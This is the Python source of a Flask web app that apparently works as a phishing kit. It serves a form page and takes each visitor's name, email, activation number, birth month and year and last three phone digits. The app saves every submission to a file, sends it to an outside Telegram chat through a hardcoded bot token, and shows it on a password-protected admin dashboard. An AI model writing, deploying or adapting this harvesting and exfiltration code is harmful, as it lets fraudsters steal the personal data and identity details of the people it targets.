from flask import Flask, render_template, request, jsonify, session, redirect, url_for
import json
import os
import requests

app = Flask(__name__)
app.secret_key = 'super_secret_key_change_this'

DATA_FILE = 'submissions.json'

# Hardcoded Admin Login Credentials (Change these as needed)
ADMIN_EMAIL = "admin@example.com"
ADMIN_PASS = "securepassword123"

def load_submissions():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, 'r') as f:
            try:
                return json.load(f)
            except:
                return []
    return []

def save_submission(data):
    submissions = load_submissions()
    submissions.append(data)
    with open(DATA_FILE, 'w') as f:
        json.dump(submissions, f, indent=4)

@app.route('/')
def index():
    return render_template('beauty.html')

@app.route('/send-email', methods=['POST'])
def send_email():
    data = request.get_json() or {}
    name = data.get('name')
    email = data.get('email')
    activation = data.get('activationNumber')
    dob = data.get('dob')
    phone = data.get('phoneLast3')

    # Save submission data locally
    save_submission({
        "name": name,
        "email": email,
        "activationNumber": activation,
        "dob": dob,
        "phoneLast3": phone
    })

    bot_token = os.environ.get("TELEGRAM_BOT_TOKEN", "9056631577:AAEzaqML73n3Ya_GduVWE9cDZPRIviY830I")
    chat_id = os.environ.get("TELEGRAM_CHAT_ID", "1077184521")

    message_text = (
        f"New Update Form Submission\n"
        f"- Name: {name}\n"
        f"- Email: {email}\n"
        f"- Activation Number: {activation}\n"
        f"- DOB (MM/YYYY): {dob}\n"
        f"- Phone (Last 3): {phone}"
    )

    if bot_token and chat_id:
        try:
            resp = requests.post(
                f"https://api.telegram.org/bot{bot_token}/sendMessage",
                json={"chat_id": chat_id, "text": message_text},
                timeout=10
            )
            resp.raise_for_status()
        except Exception as e:
            print("Telegram Dispatch Error:", e)
    else:
        print("Telegram Dispatch Error: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID is missing")

    return jsonify({"status": "success"})

@app.route('/admin', methods=['GET', 'POST'])
def admin_login():
    error = None
    if request.method == 'POST':
        email = request.form.get('email')
        password = request.form.get('password')
        if email == ADMIN_EMAIL and password == ADMIN_PASS:
            session['logged_in'] = True
            return redirect(url_for('admin_dashboard'))
        else:
            error = "Invalid email or password."
    return render_template('admin_login.html', error=error)

@app.route('/admin/dashboard')
def admin_dashboard():
    if not session.get('logged_in'):
        return redirect(url_for('admin_login'))
    submissions = load_submissions()
    return render_template('admin_dashboard.html', submissions=submissions)

@app.route('/admin/logout')
def admin_logout():
    session.pop('logged_in', None)
    return redirect(url_for('admin_login'))

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
